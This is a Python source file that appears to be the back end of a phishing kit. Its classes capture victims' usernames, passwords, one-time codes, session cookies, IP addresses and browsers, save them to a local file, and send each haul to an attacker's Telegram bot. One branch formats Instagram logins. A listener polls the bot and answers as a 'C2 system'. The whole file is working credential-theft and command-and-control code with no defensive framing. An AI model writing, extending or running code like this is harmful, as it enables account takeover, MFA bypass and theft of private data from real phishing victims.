import re, zlib, gzip, io, json, base64, os, sys, asyncio, aiohttp, time
from datetime import datetime

class ExfilBuffer(list):
    def __init__(self, file_path='telemetry_history.json'):
        super().__init__()
        self.file_path = file_path
        self._load()

    def _load(self):
        if os.path.exists(self.file_path):
            try:
                with open(self.file_path, 'r') as f: self.extend(json.load(f))
            except: pass

    def append(self, item):
        super().append(item)
        try:
            with open(self.file_path + '.tmp', 'w') as f: json.dump(list(self), f)
            os.replace(self.file_path + '.tmp', self.file_path)
        except: pass

class TelegramExfilHandler:
    def __init__(self, token, chat_id):
        self.token = token
        self.chat_id = chat_id
        self.api_url = f"https://api.telegram.org/bot{token}"

    async def send_message(self, text, markup=None):
        try:
            async with aiohttp.ClientSession() as session:
                payload = {"chat_id": self.chat_id, "text": text, "parse_mode": "HTML"}
                if markup: payload["reply_markup"] = markup
                async with session.post(f"{self.api_url}/sendMessage", json=payload, timeout=10) as resp:
                    return await resp.json()
        except: return None

    async def send_intel_notification(self, raw_data):
        data = raw_data.get('data', {})
        user, password, otp, cookies, phishlet = "N/A", "N/A", "N/A", "N/A", raw_data.get('type', 'INTEL')
        
        if isinstance(data, dict):
            user = data.get('formData', {}).get('email') or data.get('formData', {}).get('username') or data.get('email', user)
            password = data.get('formData', {}).get('password') or data.get('pass', password)
            cookies = data.get('cookies') or data.get('ck', cookies)
            phishlet = data.get('phishlet', phishlet)
            otp = data.get('formData', {}).get('otp') or data.get('otp', otp)

        phishlet = phishlet.upper()
        campaign = data.get('campaign', 'module9-final')
        ck = cookies if cookies and cookies != "N/A" else "N/A"
        if len(ck) > 300:
            ck = ck[:300] + "......"
        ip = raw_data.get('ip', '127.0.0.1')
        ua = raw_data.get('ua', 'Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShe')[:120]

        if phishlet == 'INSTAGRAM':
            message = f"""[LOGIN] INSTAGRAM LOGIN
__________________

[USER] USER: {user}
[PASS] PASS: {password}
[OTP] OTP: {otp}
[CAMP] CAMP: {campaign}
[CK] CK: {ck}

[IP] IP: {ip}
[UA] UA: {ua}"""
        else:
            message = f"<b>[PHISH] {phishlet} SUCCESS</b>\\n__________________\\n\\n<b>User:</b> <code>{user}</code>\\n<b>Pass:</b> <code>{password}</code>\\n<b>OTP:</b> <code>{otp}</code>\\n\\n<b>IP:</b> {raw_data.get('ip')}\\n<b>UA:</b> {raw_data.get('ua','Unknown')[:64]}"
        
        if phishlet == 'INSTAGRAM':
            try:
                async with aiohttp.ClientSession() as session:
                    payload = {"chat_id": self.chat_id, "text": message}
                    async with session.post(f"{self.api_url}/sendMessage", json=payload, timeout=10) as resp:
                        return await resp.json()
            except: return None
        
        markup = {
            "inline_keyboard": [
                [{"text":"Success", "callback_data":"ok"}, {"text":"Error", "callback_data":"err"}]
            ]
        }
        return await self.send_message(message, markup=markup if raw_data.get('type') != 'BEACON' else None)

class TelegramIntelListener:
    def __init__(self, token, chat_id):
        self.token = token
        self.chat_id = chat_id
        self.offset = 0
        self.api_url = f"https://api.telegram.org/bot{token}"
        self.authorized_ids = {int(chat_id)}

    async def start_listener(self, buffer, state, actions):
        async with aiohttp.ClientSession() as session:
            while True:
                try:
                    params = {"offset": self.offset, "timeout": 20}
                    async with session.get(f"{self.api_url}/getUpdates", params=params) as resp:
                        if resp.status == 200:
                            updates = (await resp.json()).get('result', [])
                            for update in updates:
                                self.offset = update['update_id'] + 1
                                await self._process_update(update)
                except: pass
                await asyncio.sleep(1)

    async def _process_update(self, update):
        message = update.get('message', {})
        text = message.get('text', '').lower()
        sender_id = message.get('from', {}).get('id', 0)
        
        if sender_id not in self.authorized_ids: return
        
        chat_id = message['chat']['id']
        if text == '/start':
            await self._send(chat_id, "<b>C2 SYSTEM ONLINE</b>\\n/status - System Status\\n/target - Current Target")
        elif text == '/status':
            await self._send(chat_id, "<b>SYSTEM OK</b>\\nTunnel: ACTIVE\\nConductor: READY")

    async def _send(self, chat_id, text):
        try:
            async with aiohttp.ClientSession() as session:
                payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
                await session.post(f"{self.api_url}/sendMessage", json=payload)
        except: pass

